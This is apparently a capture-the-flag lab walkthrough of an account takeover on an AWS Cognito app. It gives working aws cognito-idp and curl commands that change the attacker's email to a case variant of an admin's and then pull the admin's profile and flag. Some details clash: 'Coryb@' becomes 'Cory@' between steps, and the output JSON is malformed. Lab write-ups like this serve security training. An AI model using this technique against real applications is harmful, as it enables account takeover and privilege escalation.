# Attack Walkthrough

1. **Get the access token** from your test account's login response or browser localStorage. Use your own already confirmed working test account' access_token

```bash
export TOKEN="<your_access_token_from_login>"
```

2. Confirm current attributes

```bash
aws cognito-idp get-user --region us-east-1 --access-token $TOKEN
```

3. Update your own test email to a case-variant of the real target found (`cory@hacksmarter.hsm`)

```bash
aws cognito-idp update-user-attributes \
  --region us-east-1 \
  --access-token $TOKEN \
  --user-attributes Name=email,Value=Coryb@hacksmarter.hsm
```

4. Confirm the change stuck

```bash
aws cognito-idp get-user --region us-east-1 --access-token $TOKEN
```

`email` is now `Cory@hacksmarter.hsm` `su` is still the attacker's own unique ID

5. Log back into the app using the attacker's own known password but the victom's case variant email

```bash
curl -s --url "$API_URL/login" -H 'content-type: application/json' \
  -H "origin: http://<frontend-bucket>.s3-website-us-east-1.amazonaws.com" \
  --data-raw '{"email":"Cory@hacksmarter.hsm","password":"<attacker_password>"}'
```

Login succeeds; the new `id_token's email` claim reads `Cory@hacksmarter.hsm` while `sub` remains the attacker's

## 7. Capture the flag

The backend's case-insensitive email lookup resolves to Cory's real database record returning Cory's role and the flag from a session backed by the attackers own Cognito account

```bash
curl -s --url "$API_URL/profile" \
  -H "authorization: Bearer <new_id_token>" \
  -H "origin: http://<frontend-bucket>.s3-website-us-east-1.amazonaws.com"

# output
{`"profile":{"email":"cory@hacksmarter.hsm","name":"Cory (Admin)","role":"admin","trips":["Moon Safari","Deep Sea Exploration"],"flag":"HSM{xxxxx`}
```
